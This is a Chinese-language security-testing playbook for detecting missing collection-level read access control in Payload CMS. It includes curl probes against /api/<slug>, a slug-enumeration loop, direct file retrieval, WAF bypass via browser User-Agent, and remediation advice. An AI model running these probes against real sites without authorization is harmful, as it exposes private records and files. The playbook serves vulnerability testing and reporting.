# Payload CMS 集合级 read 权限缺失 —— /api/&lt;collection&gt; 未授权读取

## 适用面 / 原理

Payload CMS 每个 collection 的访问控制由 config 中的 `access.read` 决定。写成
`read: () => true`（或"任何人"）时，REST 层 `/api/&lt;slug&gt;` 不做任何身份校验即返回文档列表。

REST 响应信封固定为：

```json
{"docs":[...],"totalDocs":65,"limit":200,"page":1,"totalPages":1,
 "pagingCounter":1,"hasPrevPage":false,"hasNextPage":false,
 "prevPage":null,"nextPage":null}
```

upload 类集合（`upload: true`）的文档还带 `filename / mimeType / filesize / url / sizes`，
url 形如 `https://&lt;HOST&gt;/api/&lt;slug&gt;/file/&lt;filename&gt;`，该路由通常也可匿名直取。

## 前置条件

- 目标 HTTPS 可达，**不需要**任何账号 / Cookie / Authorization / CSRF token。
- 已知或可猜出集合 slug（默认示例 `media`、`users`，其余从 /admin 前端 bundle 里 grep
  `"/api/` 或 `slug:` 得到）。

## 步骤

### 0) 指纹（可选，1 包）

```bash
curl -sk -D- -o /dev/null 'https://&lt;HOST&gt;/admin' -H 'User-Agent: Mozilla/5.0 ... Chrome/131'
# Payload 后台特征：307/302 跳 /admin/login，或直接返回 Payload 的 SPA 外壳
curl -sk 'https://&lt;HOST&gt;/api/' -H 'User-Agent: Mozilla/5.0 ... Chrome/131'
```

### 1) 主探针：未授权读集合

```bash
curl -sk --noproxy '*' \
  'https://&lt;HOST&gt;/api/media?limit=200&depth=1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

**判据**：`HTTP 200` + `content-type: application/json` + `totalDocs &gt; 0`，
且 `docs[0]` 含 `id / filename / mimeType / filesize / alt / url`。

可用查询参数（Payload REST 通用，用于扩大收割面）：

- `limit=` 上限（有的部署封顶 100，可翻页）
- `depth=1..3` 展开 relationship 字段，常常带出关联文档的完整内容
- `where[字段][equals]=值` 服务端过滤——即使只公开了 read，也可用来**枚举定位**敏感记录
- `sort=-createdAt`、`page=N`

### 2) 文件直取

```bash
curl -sk --noproxy '*' -D- -o /tmp/out.jpg \
  'https://&lt;HOST&gt;/api/media/file/&lt;filename&gt;'
# 判据：200 + image/jpeg（或对应 mime）+ 与文档 filesize 一致的字节数
```

### 3) 阴性对照（**必须做**，否则结论可能是"全站无鉴权"）

```bash
curl -sk --noproxy '*' -D- -o - 'https://&lt;HOST&gt;/api/users' \
  -H 'User-Agent: Mozilla/5.0 ... Chrome/131'
# 期望：401/403。Payload 默认 users 集合受保护。
```

- `/api/users` 403 + `/api/media` 200  =&gt; 定性为 **该集合 read 配置为公开**（本条结论）。
- 两者都 200 =&gt; 全站鉴权缺失 / 反代把所有请求当匿名放行，结论升级，但性质不同。
- 两者都 403 =&gt; 本次不成立，别硬报。

### 4) 横向扩展集合

```bash
for s in media uploads files documents images assets attachments avatars users; do
  printf '%-14s ' "$s"
  curl -sk --noproxy '*' -o /tmp/r.json -w '%{http_code} %{size_download}\n' \
    "https://&lt;HOST&gt;/api/$s?limit=1&depth=0" \
    -H 'User-Agent: Mozilla/5.0 Chrome/131'
done
```

对 200 的集合逐个跑 `limit=200&depth=1`，重点看：
- 文件名/alt 里出现的业务词（合同、invoice、kyc、backup、内部编号）
- 非图片 mime（application/pdf、csv、zip、sql）
- 文档里的 `url` 是否指向对象存储（那说明 bucket 权限也要单独判）

## 影响评估口径

单看 media 配图本身价值低（low），价值在于**证明该 CMS 的集合级 read 访问控制缺失**：
同一部署上的其他集合、以及日后新增的敏感上传，若沿用相同 access 配置即同样裸奔。
报告应写成"配置缺陷 + 暴露面证据"，不要写成"泄露 65 张图片"。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 403 / 1010 / HTML 挑战页 | CF/WAF 拦无 UA 或异常 UA，补真实浏览器 UA，必要时带 Origin/Referer |
| 404 | 集合 slug 不是 media；或部署挂在 basePath（`/cms/api/media`、`/api/payload/media`） |
| 200 但 totalDocs=0 | 集合为空，或 where 默认过滤（多租户/tenant 字段），尝试 `?where[tenant][equals]=1` 之类 |
| 200 但 docs 只有 id | `access.read` 返回了字段白名单（Payload 的 field-level access），可换 `depth` 或换集合 |
| 文件 url 下载 403 | 对象存储私有（S3 签名），只泄元数据；此时仍算 read 权限缺失 |

## 修复建议

- 显式收紧 `access.read`：`read: ({ req: { user } }) =&gt; !!user` 或按角色；
- 匿名只允许读必要字段（field-level access），不要整文档放开；
- upload 类集合若文件需公开访问，用 CDN/前置反代做静态分发，别把 collection list 一起放开。
